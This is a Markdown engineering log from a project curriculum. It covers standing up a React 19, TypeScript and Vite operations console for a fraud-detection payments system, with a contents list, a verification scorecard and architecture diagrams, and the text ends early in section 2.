<div align="center">

<!-- Top Banner -->
<p align="center">
  <img src="../../../assets/banner.svg" alt="NOVARIS Banner" width="100%" />
</p>

# 🎨 NOVARIS • Engineering Action Log — DAY 57
## React Project Setup: Standing Up the NOVARIS Operations Console (`React 19.3.1` + `TypeScript 7.1.2` Strict Mode + `Vite 8.4.5` Native ESM + Semantic FinTech Shell Tokens + `Vitest 5.1.2` DOM Suite)
### Phase 5 Kickoff (`Week 9, Day 57`): Transforming NOVARIS's Certified Backend & `<12ms` Fraud AI Engine Into a Sleek, Type-Safe Browser Operations Deck Without Breaking Same-Origin Isolation

<p align="center">
  <img src="https://img.shields.io/badge/Milestone-Day_57_of_84_(React_Project_Setup)-00E5FF?style=flat-square&logo=react&logoColor=white" alt="Day 57" />
  <img src="https://img.shields.io/badge/Phase-5_of_6:_Frontend_%2B_MLOps-7C4DFF?style=flat-square&logo=vite&logoColor=white" alt="Phase 5" />
  <img src="https://img.shields.io/badge/Level-Zero_to_Principal_(Beginner_Friendly)-FFA000?style=flat-square&logo=academia&logoColor=white" alt="Level" />
  <img src="https://img.shields.io/badge/Status-VERIFIED_(100%25_Certified)-00E676?style=flat-square&logo=checkbox&logoColor=white" alt="Verified" />
  <img src="https://img.shields.io/badge/React-19.3.1_(StrictMode_Fiber_VDOM)-61DAFB?style=flat-square&logo=react&logoColor=black" alt="React 19.3.1" />
  <img src="https://img.shields.io/badge/TypeScript-7.1.2_(tsc_--noEmit_0_Errors)-3178C6?style=flat-square&logo=typescript&logoColor=white" alt="TypeScript 7.1.2" />
  <img src="https://img.shields.io/badge/Vite-8.4.5_(313ms_Dev_%7C_156ms_Build)-646CFF?style=flat-square&logo=vite&logoColor=white" alt="Vite 8.4.5" />
  <img src="https://img.shields.io/badge/Vitest-5.1.2_%2B_Testing_Library_(5%2F5_PASS)-6E9F18?style=flat-square&logo=vitest&logoColor=white" alt="Vitest 5/5" />
  <img src="https://img.shields.io/badge/Security-0_npm_Audit_Vulnerabilities-00C853?style=flat-square&logo=npm&logoColor=white" alt="0 Vulnerabilities" />
  <img src="https://img.shields.io/badge/Live_ESM_Probe-200_OK_(_%2B_%40vite%2Fclient_%2B_main.tsx)-00E676?style=flat-square&logo=speedtest&logoColor=white" alt="Live ESM Probe" />
  <img src="https://img.shields.io/badge/Outcome-Dev_server_running%2C_blank_shell_live.-00C853?style=flat-square&logo=checkmarx&logoColor=white" alt="Outcome" />
</p>

---

</div>

> **Curriculum Specification Reference:** `NOVARIS — 84-Day Master Curriculum (Phase 5: Frontend + MLOps, Week 9, Day 57)`  
> **Topic:** `React Project Setup` (`React 19, TypeScript, and Vite — stand up the dashboard project from nothing.`)  
> **Resources & Labs Completed:**  
> * **R1 (Resource):** *React Official Documentation ([`react.dev/learn`](https://react.dev/learn) — Describing UI declaratively, `createRoot`, `<StrictMode>`, `useState`, Virtual DOM reconciliation).*  
> * **L2 (Scaffold Lab):** *Scaffold [`frontend/`](../../../frontend/README.md) from scratch with `React 19.3.1`, `TypeScript 7.1.2`, `Vite 8.4.5`, modular CSS design tokens (`src/styles/`), four clean shell components (`ShellHeader`, `BlankWorkspaceCanvas`, `VirtualDomProbe`, `ArchitectureBlueprintPane`), composite strict `tsconfig.*.json` configs, dev proxy routes (`/api/gateway`, `/api/fraud`, `/ws`), and `Vitest 5.1.2` + Testing Library JSDOM tests (`tests/App.test.tsx`).*  
> * **L3 (Verification Lab):** *Execute automated verification via [`verify_day57_react.ps1`](../../../scripts/frontend/verify_day57_react.ps1) / [`verify_day57_react.sh`](../../../scripts/frontend/verify_day57_react.sh) confirming zero TypeScript errors (`tsc -b --noEmit`), `5/5` JSDOM Vitest specs passing, clean production bundle (`156ms` build), and live Vite dev server (`313ms` cold ready) serving `HTTP 200` on `/`, `/@vite/client`, `/src/main.tsx`, and `/src/App.tsx`.*  
> **Outcome Certified:** **`Dev server running, blank shell live.`** (`DAY_57_REACT_VITE_SHELL_VERIFIED`)

---

## 📑 Master Table of Contents

1. [Preface & Executive Summary: Why NOVARIS Opens Phase 5 With an Honest, Zero-Mock Blank Operations Shell](#1-preface--executive-summary-why-novaris-opens-phase-5-with-an-honest-zero-mock-blank-operations-shell)
   - [1.1 Verified Day 57 Engineering Scorecard (`TypeScript + Vitest + Vite Build + Live HTTP Probe`)](#11-verified-day-57-engineering-scorecard-typescript--vitest--vite-build--live-http-probe)
   - [1.2 End-to-End Architectural Blueprint (`Browser :5173 <-> Vite Native ESM <-> Phase 1–4 Backend Proxies`)](#12-end-to-end-architectural-blueprint-browser-5173--vite-native-esm--phase-14-backend-proxies)
2. [From Scratch Story Bridge: Connecting Phase 4's Certified Sub-12ms AI Brain (`Days 43–56`) to Human Eyes (`Day 57`)](#2-from-scratch-story-bridge-connecting-phase-4s-certified-sub-12ms-ai-brain-days-4356-to-human-eyes-day-57)
   - [2.1 Why High-Throughput Backends Still Fail Operators Without Real-Time Observability](#21-why-high-throughput-backends-still-fail-operators-without-real-time-observability)
   - [2.2 Why Day 57 Deliberately Builds a Clean Blank Shell With Zero Mock Transactions](#22-why-day-57-deliberately-builds-a-clean-blank-shell-with-zero-mock-transactions)
3. [Absolute Beginner's Computer Science & Frontend Systems Lexicon (`28` Foundational Terms)](#3-absolute-beginners-computer-science--frontend-systems-lexicon-28-foundational-terms)
   - [3.1 Complete Day 57 Verified NPM Stack & Artifact Inventory](#31-complete-day-57-verified-npm-stack--artifact-inventory)
4. [First-Principles Computer Science Theory: Browser Critical Path, Virtual DOM Fiber Math, Native ESM (`Vite`) & TypeScript Type Theory](#4-first-principles-computer-science-theory-browser-critical-path-virtual-dom-fiber-math-native-esm-vite--typescript-type-theory)
   - [4.1 How a Web Browser Turns HTML Bytes Into Pixels (Critical Rendering Path & Reflow Cost)](#41-how-a-web-browser-turns-html-bytes-into-pixels-critical-rendering-path--reflow-cost)
   - [4.2 Imperative DOM Mutation (`jQuery`-Era Bugs) vs Declarative `UI = f(state)` (`React 19`)](#42-imperative-dom-mutation-jquery-era-bugs-vs-declarative-ui--fstate-react-19)
   - [4.3 Inside React's Virtual DOM & Fiber Heuristic Diffing ($O(n^3)$ Exact Tree Edit Distance vs $O(n)$ Reconciliation)](#43-inside-reacts-virtual-dom--fiber-heuristic-diffing-on3-exact-tree-edit-distance-vs-on-reconciliation)
   - [4.4 React 19 `<StrictMode>` Purity Auditing: Why Development Renders Twice Intentionally](#44-react-19--purity-auditing-why-development-renders-twice-intentionally)
   - [4.5 Legacy Monolithic Bundlers (`Webpack`) vs `Vite 8` Bundleless Native ESM & Hot Module Replacement (`HMR`)](#45-legacy-monolithic-bundlers-webpack-vs-vite-8-bundleless-native-esm--hot-module-replacement-hmr)
   - [4.6 TypeScript 7 Structural Type System, Union Exhaustiveness, Zero-Runtime Erasure & Type Narrowing](#46-typescript-7-structural-type-system-union-exhaustiveness-zero-runtime-erasure--type-narrowing)
   - [4.7 Browser Same-Origin Policy (`SOP`), CORS Hazards & Vite Reverse-Proxy Symmetry (`:5173 -> :8080 / :8090`)](#47-browser-same-origin-policy-sop-cors-hazards--vite-reverse-proxy-symmetry-5173---8080--8090)
   - [4.8 Design Tokens (`--nv-*` CSS Custom Properties) vs Premature Library Coupling (`Day 57 -> Day 58` Bridge)](#48-design-tokens---nv--css-custom-properties-vs-premature-library-coupling-day-57---day-58-bridge)
5. [Complete Line-by-Line Code Walkthrough Across Every Day 57 Artifact](#5-complete-line-by-line-code-walkthrough-across-every-day-57-artifact)
   - [5.1 Package & Dependency Pinning (`frontend/package.json`)](#51-package--dependency-pinning-frontendpackagejson)
   - [5.2 Composite TypeScript Project References (`tsconfig.json`, `tsconfig.app.json`, `tsconfig.node.json`)](#52-composite-typescript-project-references-tsconfigjson-tsconfigappjson-tsconfignodejson)
   - [5.3 Vite 8 Engine, Proxy Boundary & JSDOM Test Harness (`frontend/vite.config.ts`)](#53-vite-8-engine-proxy-boundary--jsdom-test-harness-frontendviteconfigts)
   - [5.4 Single-Root HTML5 Shell & Ambient Env Types (`index.html` & `src/vite-env.d.ts`)](#54-single-root-html5-shell--ambient-env-types-indexhtml--srcvite-envdts)
   - [5.5 Strict Immutable Types & Environment Contract (`src/types/shell.ts` & `src/config/environment.ts`)](#55-strict-immutable-types--environment-contract-srctypesshellts--srcconfigenvironmentts)
   - [5.6 FinTech Obsidian Design System Tokens & Layout CSS (`src/styles/tokens.css` & `shell.css`)](#56-fintech-obsidian-design-system-tokens--layout-css-srcstylestokenscss--shellcss)
   - [5.7 UI Shell Components (`ShellHeader.tsx`, `BlankWorkspaceCanvas.tsx`, `VirtualDomProbe.tsx`, `ArchitectureBlueprintPane.tsx`)](#57-ui-shell-components-shellheadertsx-blankworkspacecanvastsx-virtualdomprobetsx-architectureblueprintpanetsx)
   - [5.8 Root Composition, React 19 `createRoot` & Automated DOM Specs (`App.tsx`, `main.tsx`, `tests/App.test.tsx`)](#58-root-composition-react-19-createroot--automated-dom-specs-apptsx-maintsx-testsapptesttsx)
   - [5.9 Cross-Platform Live Verification Runners (`scripts/frontend/verify_day57_react.{ps1,sh}`)](#59-cross-platform-live-verification-runners-scriptsfrontendverify_day57_reactps1sh)
6. [Worked Pencil-and-Paper Execution Traces (Browser Boot, Virtual DOM Diff & Type Narrowing)](#6-worked-pencil-and-paper-execution-traces-browser-boot-virtual-dom-diff--type-narrowing)
7. [Architectural Trade-Off Analysis (`Vite vs Next.js`, `Custom Tokens vs Day 58 Tailwind`, `Vitest JSDOM vs Headless Browser`)](#7-architectural-trade-off-analysis-vite-vs-nextjs-custom-tokens-vs-day-58-tailwind-vitest-jsdom-vs-headless-browser)
8. [Real Discovery & Troubleshooting Playbook (`TS5102: baseUrl Removed in TypeScript 7.1.2` + `10` Common Frontend Pitfalls)](#8-real-discovery--troubleshooting-playbook-ts5102-baseurl-removed-in-typescript-712--10-common-frontend-pitfalls)
9. [Step-by-Step Hands-On Beginner Verification Laboratories (`Labs A-D`)](#9-step-by-step-hands-on-beginner-verification-laboratories-labs-a-d)
10. [Principal Frontend & FinTech Systems Interview Q&A Bank (`20` Deep Questions)](#10-principal-frontend--fintech-systems-interview-qa-bank-20-deep-questions)
11. [Complete Verbatim Executed Command Outputs & Certified Proof](#11-complete-verbatim-executed-command-outputs--certified-proof)
12. [Step-by-Step Beginner Reproduction Commands (Windows PowerShell & Linux/macOS/WSL2 Bash)](#12-step-by-step-beginner-reproduction-commands-windows-powershell--linuxmacoswsl2-bash)
13. [Appendix A — Verbatim Frontend Configuration & Build Source (`package.json`, `tsconfig.*.json`, `vite.config.ts`, `index.html`, `vite-env.d.ts`)](#13-appendix-a--verbatim-frontend-configuration--build-source-packagejson-tsconfigjson-viteconfigts-indexhtml-vite-envdts)
14. [Appendix B — Verbatim Domain Types, Design Tokens, CSS & React 19 Shell Source Files](#14-appendix-b--verbatim-domain-types-design-tokens-css--react-19-shell-source-files)
15. [Appendix C — Verbatim Vitest Suite & Cross-Platform Live Verification Runners (`tests/`, `scripts/frontend/`)](#15-appendix-c--verbatim-vitest-suite--cross-platform-live-verification-runners-tests-scriptsfrontend)
16. [Master Day 57 Quick-Reference Cheat Sheet & Outlook to Day 58 (`TailwindCSS + Shadcn UI`)](#16-master-day-57-quick-reference-cheat-sheet--outlook-to-day-58-tailwindcss--shadcn-ui)
17. [Extended Beginner-to-Principal Compendium: How Vite, Oxc, ES Modules & Browser TCP Sockets Work Under the Hood](#17-extended-beginner-to-principal-compendium-how-vite-oxc-es-modules--browser-tcp-sockets-work-under-the-hood)
18. [React 19 Fiber Architecture Deep Dive: Lanes, Hooks Linked-Lists, Commit Phases & Automatic Batching](#18-react-19-fiber-architecture-deep-dive-lanes-hooks-linked-lists-commit-phases--automatic-batching)
19. [FinTech Frontend Security, Type Safety & Accessibility Engineering Standards (`OWASP XSS`, `WCAG`, `CSP`)](#19-fintech-frontend-security-type-safety--accessibility-engineering-standards-owasp-xss-wcag-csp)
20. [Appendix D — Complete Verbatim Design System & Component Source Files (`tokens.css`, `shell.css`, `ShellHeader.tsx`, `BlankWorkspaceCanvas.tsx`, `VirtualDomProbe.tsx`, `ArchitectureBlueprintPane.tsx`, `index.html`, `vite-env.d.ts`, `tests/setup.ts`)](#20-appendix-d--complete-verbatim-design-system--component-source-files-tokenscss-shellcss-shellheadertsx-blankworkspacecanvastsx-virtualdomprobetsx-architectureblueprintpanetsx-indexhtml-vite-envdts-testssetupts)
21. [Appendix E — Complete Verbatim Cross-Platform Live Verification Runners (`verify_day57_react.ps1` & `verify_day57_react.sh`)](#21-appendix-e--complete-verbatim-cross-platform-live-verification-runners-verify_day57_reactps1--verify_day57_reactsh)
22. [Worked Mastery Self-Assessment & Frontend Systems Drills (`10` Solved Problems)](#22-worked-mastery-self-assessment--frontend-systems-drills-10-solved-problems)
23. [Complete Day 57 Study Flashcards & Phase 5 Launch Certification Seal](#23-complete-day-57-study-flashcards--phase-5-launch-certification-seal)
24. [Zero-Knowledge Complete Phase 5 Stack Encyclopedia: Every Technology Used Across Days 57–70 Explained From Scratch](#24-zero-knowledge-complete-phase-5-stack-encyclopedia-every-technology-used-across-days-5770-explained-from-scratch)
25. [Stack 1 Deep Dive (`Day 57`): React 19 — Components, JSX, Props, Hooks, Virtual DOM & Fiber Diffing](#25-stack-1-deep-dive-day-57-react-19--components-jsx-props-hooks-virtual-dom--fiber-diffing)
26. [Stack 2 Deep Dive (`Day 57`): TypeScript 7 — Static Type Checking, Type Erasure, Unions & Strict FinTech Null Safety](#26-stack-2-deep-dive-day-57-typescript-7--static-type-checking-type-erasure-unions--strict-fintech-null-safety)
27. [Stack 3 Deep Dive (`Day 57`): Vite 8 — Native ES Modules, Cold-Boot Physics, HMR & Reverse Proxying](#27-stack-3-deep-dive-day-57-vite-8--native-es-modules-cold-boot-physics-hmr--reverse-proxying)
28. [Stack 4 Deep Dive (`Day 57`): Vitest 5, JSDOM & React Testing Library — Automated UI Reliability Without Chrome](#28-stack-4-deep-dive-day-57-vitest-5-jsdom--react-testing-library--automated-ui-reliability-without-chrome)
29. [Stacks 5 & 6 Preview (`Day 58`): TailwindCSS & Shadcn UI — Utility Design Systems & Accessible Owned Primitives](#29-stacks-5--6-preview-day-58-tailwindcss--shadcn-ui--utility-design-systems--accessible-owned-primitives)
30. [Stack 7 Preview (`Day 59`): Full-Duplex WebSockets (`ws://`) vs Polling — Event Streaming Into the Browser](#30-stack-7-preview-day-59-full-duplex-websockets-ws-vs-polling--event-streaming-into-the-browser)
31. [Stacks 8 & 9 Preview (`Days 60–61`): Apache ECharts (`HTML5 Canvas` Telemetry) & TreeSHAP Visual Attribution Bars](#31-stacks-8--9-preview-days-6061-apache-echarts-html5-canvas-telemetry--treeshap-visual-attribution-bars)
32. [Stack 10 Preview (`Days 63–64`): TanStack Query — Server Cache vs Client UI State (`Zero Mock Data`)](#32-stack-10-preview-days-6364-tanstack-query--server-cache-vs-client-ui-state-zero-mock-data)
33. [Stack 11 Preview (`Days 65–66`): Apache Airflow — DAG Graph Theory, Scheduling, Retries & Nightly Fraud Retraining](#33-stack-11-preview-days-6566-apache-airflow--dag-graph-theory-scheduling-retries--nightly-fraud-retraining)
34. [Stack 12 Preview (`Day 67`): MLflow Experiment Tracking & Model Registry (`Staging -> Production` Lineage)](#34-stack-12-preview-day-67-mlflow-experiment-tracking--model-registry-staging---production-lineage)
35. [Stack 13 Preview (`Days 68–70`): Evidently AI — Covariate vs Concept Drift (`PSI`, `KS`, `Wasserstein`) & Closed-Loop Retraining](#35-stack-13-preview-days-6870-evidently-ai--covariate-vs-concept-drift-psi-ks-wasserstein--closed-loop-retraining)
36. [End-to-End Phase 5 Data & Closed-Loop Lifecycle (`Checkout -> WebSocket -> SHAP Triage -> Postgres -> Airflow -> MLflow -> Live Reload`)](#36-end-to-end-phase-5-data--closed-loop-lifecycle-checkout---websocket---shap-triage---postgres---airflow---mlflow---live-reload)
37. [Complete Extended Shell CSS Reference (`tokens.css` & `shell.css`) & Beginner Verification Checklist](#37-complete-extended-shell-css-reference-tokenscss--shellcss--beginner-verification-checklist)
38. [Mathematical Foundations of Declarative React 19 UI & Heuristic Tree Reconciliation (`O(n^3)` vs `O(n)`)](#38-mathematical-foundations-of-declarative-react-19-ui--heuristic-tree-reconciliation-on3-vs-on)
39. [React 19 Internals From Zero: Double-Buffered Fiber Trees, Automatic JSX, Lane Bitmasks & Batching](#39-react-19-internals-from-zero-double-buffered-fiber-trees-automatic-jsx-lane-bitmasks--batching)
40. [TypeScript 7 Compiler Pipeline & Type Algebra (`Sum |`, `Product &`, Top/Bottom Lattice & Erasure)](#40-typescript-7-compiler-pipeline--type-algebra-sum--product--topbottom-lattice--erasure)
41. [Vite 8 Graph Theory & Build Physics (`ESM DAG`, Cache-Hit Ratio `93.68%`, SSA Tree-Shaking & SOP Proxy)](#41-vite-8-graph-theory--build-physics-esm-dag-cache-hit-ratio-9368-ssa-tree-shaking--sop-proxy)
42. [DIY From-Scratch Practical Coding Labs (`35`-Line Virtual DOM Engine, TS Financial Math & Bundlerless ESM)](#42-diy-from-scratch-practical-coding-labs-35-line-virtual-dom-engine-ts-financial-math--bundlerless-esm)
43. [Data Science & ML Telemetry Foundations Surfaced by the NOVARIS Operations Console (`0-30/30-70/70-100`, `SHAP`, Quantiles & Ring Buffers)](#43-data-science--ml-telemetry-foundations-surfaced-by-the-novaris-operations-console-0-3030-7070-100-shap-quantiles--ring-buffers)
44. [Statistical Drift & Automated MLOps Mathematics (`PSI`, `KS`, `Wasserstein-1`, Label Delay & Challenger Gates)](#44-statistical-drift--automated-mlops-mathematics-psi-ks-wasserstein-1-label-delay--challenger-gates)
45. [FinTech Domain Knowledge & Compliance Guide (`Auth -> Settlement -> Chargeback`, `CNP` Attacks, `PCI-DSS` Masking)](#45-fintech-domain-knowledge--compliance-guide-auth---settlement---chargeback-cnp-attacks-pci-dss-masking)
46. [Annotated End-to-End File-by-File Deep Reference (`index.html -> main.tsx -> App.tsx -> Components -> Vitest`)](#46-annotated-end-to-end-file-by-file-deep-reference-indexhtml---maintsx---apptsx---components---vitest)
47. [Twelve Solved Principal Troubleshooting & Frontend Architecture Case Studies (`S1–S12`)](#47-twelve-solved-principal-troubleshooting--frontend-architecture-case-studies-s1s12)
48. [Extended Phase 5 Beginner-to-Principal Glossary (`Terms 29–60`)](#48-extended-phase-5-beginner-to-principal-glossary-terms-2960)
49. [Extended Principal Engineering Interview Q&A Bank (`Questions 21–35`)](#49-extended-principal-engineering-interview-qa-bank-questions-2135)
50. [Master Phase 5 Architectural Progression Diagram & Final Day 57 Graduation Seal](#50-master-phase-5-architectural-progression-diagram--final-day-57-graduation-seal)
51. [Browser Memory Physics: V8 Generational Garbage Collection, Reference Cycles & Closure Leak Prevention](#51-browser-memory-physics-v8-generational-garbage-collection-reference-cycles--closure-leak-prevention)
52. [HTTP/1.1 vs HTTP/2 Multiplexing vs WebSocket Wire Dissection & Vite Proxy TCP Packet Trace](#52-http11-vs-http2-multiplexing-vs-websocket-wire-dissection--vite-proxy-tcp-packet-trace)
53. [Exact Polyglot Wire Symbiosis: Python Pydantic v2 `schemas.py` Mapped Line-for-Line Into TypeScript 7 Interfaces](#53-exact-polyglot-wire-symbiosis-python-pydantic-v2-schemaspy-mapped-line-for-line-into-typescript-7-interfaces)
54. [Side-by-Side Comparison: Imperative Vanilla JS vs React 19 Declarative TypeScript Across Real FinTech Tasks](#54-side-by-side-comparison-imperative-vanilla-js-vs-react-19-declarative-typescript-across-real-fintech-tasks)
55. [Step-by-Step Build-From-Scratch Manual (`Empty Folder -> Live Verified React 19 + TS 7 + Vite 8 Shell`)](#55-step-by-step-build-from-scratch-manual-empty-folder---live-verified-react-19--ts-7--vite-8-shell)
56. [Master Phase 5 Quantitative Mathematics, Big-O Complexity & Formula Quick-Reference Compendium](#56-master-phase-5-quantitative-mathematics-big-o-complexity--formula-quick-reference-compendium)
57. [Extended Phase 5 Flashcards (`F6–F25`) Across Frontend Systems, Data Science & Closed-Loop MLOps](#57-extended-phase-5-flashcards-f6f25-across-frontend-systems-data-science--closed-loop-mlops)
58. [Final Comprehensive Day 57 Sign-Off & Weeks 9–10 Execution Readiness Matrix](#58-final-comprehensive-day-57-sign-off--weeks-910-execution-readiness-matrix)
59. [Browser Event Loop Physics: Microtasks, Macrotasks, `requestAnimationFrame` & UI Frame Ordering](#59-browser-event-loop-physics-microtasks-macrotasks-requestanimationframe--ui-frame-ordering)
60. [CSS Engine Internals: Specificity Vectors `(a,b,c)`, `--nv-*` Runtime Resolution & GPU Compositing Layers](#60-css-engine-internals-specificity-vectors-abc---nv--runtime-resolution--gpu-compositing-layers)
61. [FinTech Browser Security Architecture: JWT Threat Models, CSRF vs CORS & Content Security Policy (`CSP`)](#61-fintech-browser-security-architecture-jwt-threat-models-csrf-vs-cors--content-security-policy-csp)
62. [React 19 Complete Hooks & Concurrent Primitives Compendium (`useState` to `useOptimistic` With NOVARIS Examples)](#62-react-19-complete-hooks--concurrent-primitives-compendium-usestate-to-useoptimistic-with-novaris-examples)
63. [TypeScript 7 Generics, `keyof`, `ReturnType` & Template Literal Event Contracts From Scratch](#63-typescript-7-generics-keyof-returntype--template-literal-event-contracts-from-scratch)
64. [Inside `Vitest 5` + `JSDOM 31` + `Testing Library 16`: Module Graph Transforms, `vi.useFakeTimers` & Event Dispatch](#64-inside-vitest-5--jsdom-31--testing-library-16-module-graph-transforms-viusefaketimers--event-dispatch)
65. [Line-by-Line Teaching Commentary Across Core Day 57 Statements (`vite.config.ts`, `main.tsx`, `tokens.css`, `ShellHeader.tsx`)](#65-line-by-line-teaching-commentary-across-core-day-57-statements-viteconfigts-maintsx-tokenscss-shellheadertsx)
66. [Extended Phase 5 MLOps Mathematics: Jensen-Shannon Drift, Brier Murphy Decomposition & PR-AUC Threshold Proof](#66-extended-phase-5-mlops-mathematics-jensen-shannon-drift-brier-murphy-decomposition--pr-auc-threshold-proof)
67. [Phase 6 Production Containerization Preview: Multi-Stage Vite -> Unprivileged Nginx Ingress Routing](#67-phase-6-production-containerization-preview-multi-stage-vite---unprivileged-nginx-ingress-routing)
68. [Extended Worked Quantitative & Architectural Practice Problems (`Problems 11–25` Solved End-to-End)](#68-extended-worked-quantitative--architectural-practice-problems-problems-1125-solved-end-to-end)
69. [Pre-Day 58 Readiness Scorecard & Extended Study Map (`Days 57 -> 70`)](#69-pre-day-58-readiness-scorecard--extended-study-map-days-57---70)
70. [Master Zero-to-Principal Day 57 Encyclopedia Completion Seal](#70-master-zero-to-principal-day-57-encyclopedia-completion-seal)

---

## 1. Preface & Executive Summary: Why NOVARIS Opens Phase 5 With an Honest, Zero-Mock Blank Operations Shell

Pause for one moment and look back at what NOVARIS accomplished over **Days 01–56 (`Phases 1–4`)**:
- A cryptographically hardened **5-layer Go API Gateway** (`JWT`, `Token Bucket`, `HMAC-SHA256`, `Idempotency`, `Double-Entry OCC` + `Redlock`),
- An **Apache Kafka KRaft + Transactional Outbox** event pipeline (`Murmur2` deterministic per-account FIFO ordering + DLQ),
- A **Real-Time Adaptive Fraud AI Engine (`services/fraud-ml`)** combining **XGBoost (`PR-AUC = 0.8452`)**, **C++ ONNX Runtime (`9.54ms` live Grafana `k6` HTTP P99)**, **exact Lundberg TreeSHAP explanations (`1.51e-14` additivity)**, **Canonical Feast `0.67.0` Feature Store (`0.00e+00` skew)**, and a self-healing **Martin Fowler `CircuitBreaker`**.

Yet if someone walks up to your laptop right now and asks: *"Show me NOVARIS running!"*—you have to open four terminal windows and read raw JSON logs! Humans cannot inspect `3,500` payments/second in `cmd.exe`, and fraud analysts cannot click **Confirm Fraud** or **Mark False Positive** inside a headless Go test!

**Phase 5 (`Weeks 9–10`, `Days 57–70`) solves both human observability AND continuous self-improvement:**
1. **Week 9 (`Days 57–64`):** Builds the interactive **React 19 Operations Dashboard, WebSocket Live Stream, Apache ECharts Telemetry Deck, TreeSHAP Analyst Triage Queue, and Merchant Checkout Simulator**.
2. **Week 10 (`Days 65–70`):** Closes the MLOps feedback loop using **Apache Airflow nightly retraining DAGs, MLflow Model Registry, and Evidently AI drift monitoring**.

Every monumental web console starts cleanly at **Day 57 — React Project Setup (`React 19, TypeScript, and Vite — stand up the dashboard project from nothing`)**. Instead of jumping ahead into messy mock JSON tables or skipping straight to styling libraries before TypeScript and Vite work cleanly, today builds an **institutional-grade, visually crisp dark-mode Blank Operations Shell** where:
- Zero fake business metrics appear (`Days 59` and `64` wire live WebSockets and `TanStack Query`),
- **React `19.3.1`**, **TypeScript `7.1.2` (`strict: true`)**, **Vite `8.4.5`**, and **Vitest `5.1.2`** are installed cleanly with **`0` npm audit vulnerabilities**,
- Same-origin dev proxies (`/api/gateway -> :8080`, `/api/fraud -> :8090`, `/ws -> ws://:8080`) are pre-wired in [`vite.config.ts`](../../../frontend/vite.config.ts),
- An interactive **Virtual DOM Reconciliation Probe** lets beginners click live React state mutations and inspect **UI = f(state)** DOM diffing firsthand!

---

### 1.1 Verified Day 57 Engineering Scorecard (`TypeScript + Vitest + Vite Build + Live HTTP Probe`)

Every single line in the scorecard below was executed and observed live inside `C:\Users\Tokachichu SriCharan\OneDrive\Documents\GitHub\novaris\frontend`:

| Verification Layer | Command / Mechanism | Observed Result | Timing / Size Metric |
| :--- | :--- | :--- | :--- |
| **Package Integrity & Audit** | `npm install` (`Node v24.14.0`, `npm 11.9.0`) | `99` packages added (`react@19.3.1`, `vite@8.4.5`, `typescript@7.1.2`, `vitest@5.1.2`) | **`0 vulnerabilities`** (`24s` install) |
| **Composite Strict Type Check** | `npm run typecheck` (`tsc -b --noEmit`) | **`0` TypeScript errors** (`strict`, `noUnusedLocals`, `noUncheckedIndexedAccess`, `erasableSyntaxOnly`) | Caught & fixed legacy `TS5102` `baseUrl` removal |
| **DOM & Component Unit Specs** | `npm run test` (`vitest run` + `jsdom@31.3.0`) | **`5 / 5` specs PASSED (`100%`)** (`tests/App.test.tsx`) | `154ms` test exec (`2.13s` total) |
| **Production Chunk Build** | `npm run build` (`tsc -b && vite build`) | **`22` modules transformed**, `dist/` compiled cleanly with source maps | **`156ms`** build (`react-vendor`: `67.92 kB` gzip; app JS: `4.58 kB` gzip) |
| **Live Vite ESM Dev Server** | `verify_day57_react.ps1` against `127.0.0.1:15173` | **`HTTP 200 OK`** on `/`, `/@vite/client`, `/src/main.tsx`, `/src/App.tsx` | **`313ms` Vite cold startup** |

---

### 1.2 End-to-End Architectural Blueprint (`Browser :5173 <-> Vite Native ESM <-> Phase 1–4 Backend Proxies`)

#### Diagram A: Vite Bundleless Development Architecture & Backend Reverse Proxy Map

```mermaid
flowchart LR
    subgraph Browser["Browser Tab (http://127.0.0.1:5173)"]
        HTML["index.html\n<div id='root'></div>"]
        Main["/src/main.tsx\ncreateRoot + StrictMode"]
        App["App.tsx\nShellHeader | BlankWorkspaceCanvas\nVirtualDomProbe | ArchitectureBlueprintPane"]
        HTML -->|"native <script type='module'>"| Main --> App
    end

    subgraph Vite["Vite 8.4.5 Dev Server (313ms Cold Boot)"]
        Deps["Pre-Bundled Deps\n(.vite/deps: react, react-dom)"]
        Oxc["On-Demand TSX Compiler\n+ CSS Token Injection"]
        HMR["/@vite/client\nWebSocket HMR Diff Push"]
        Proxy["Reverse Proxy Engine\n(Eliminates Browser CORS)"]
    end

    subgraph Backend["Certified Phases 1–4 Polyglot Core"]
        GW["Go 5-Layer Gateway\nhttp://127.0.0.1:8080\n(+ Day 59 WS Hub)"]
        ML["Fraud-ML ONNX + SHAP\nhttp://127.0.0.1:8090\n(<12ms P99 Scoring)"]
    end

    Browser <-->|"Native ESM HTTP /src/*"| Oxc
    Browser <-->|"Cached ESM"| Deps
    HMR -.->|"Hot Swap Module"| Browser
    App -.->|"/api/gateway/* & /ws (Days 59–64)"| Proxy
    App -.->|"/api/fraud/* (Days 61–64)"| Proxy
    Proxy --> GW
    Proxy --> ML
```

#### Diagram B: Inside React 19 Virtual DOM Reconciliation (`Day 57 Concept Box`)

```mermaid
sequenceDiagram
    actor Operator as Operator / Fraud Analyst
    participant Button as "<VirtualDomProbe /> Button"
    participant Hook as "React 19 useState Queue"
    participant VDOM as "Fiber Virtual DOM Diff Engine"
    participant RealDOM as "Browser Live DOM Tree"

    Note over RealDOM: <header>NOVARIS</header> + <main>Probe #1 (CLEARED)</main> + <footer>Zero Mock</footer>
    Operator->>Button: Clicks "Trigger Triage State (54)"
    Button->>Hook: setProbe(prev => ({ renderCycle: 2, score: 54 }))
    Hook->>VDOM: Re-invoke VirtualDomProbe() in memory (~0.05ms JS object diff)
    VDOM->>VDOM: Diff Old Fiber vs New Fiber:<br/>• <header> identical -> SKIP<br/>• <footer> identical -> SKIP<br/>• cycle/action/score/band text changed -> MARK DIRTY
    VDOM->>RealDOM: Commit ONLY 4 tiny text node mutations (zero layout wipe!)
    Note over RealDOM: <header> DOM node stays the EXACT same object reference in RAM!
```

---

## 2. From Scratch Story Bridge: Connecting Phase 4's Certified Sub-12ms AI Brain (`Days 43–56`) to Human Eyes (`Day 57`)

### 2.1 Why High-Throughput Backends Still Fail Operators Without Real-Time Observability

Imagine walking into an air traffic control tower that has radar antennas, jet transponders, and automated collision-avoidance microchips—but **no radar screens**. The radar works at 10,000 calculations per second, yet human air traffic controllers cannot see a single blip, cannot investigate an ambiguous radar echo, and cannot mark whether an alert was a flock of birds or a rogue drone.

That is **exact state of NOVARIS at the end of Day 56**:
- In **Phase 1–3 (`services/gateway`)**, payments flow through 5 cryptographic/concurrency safety layers (`JWT`, `Token Bucket`, `HMAC`, `Idempotency`, `OCC + Redlock`) and emit Kafka events.
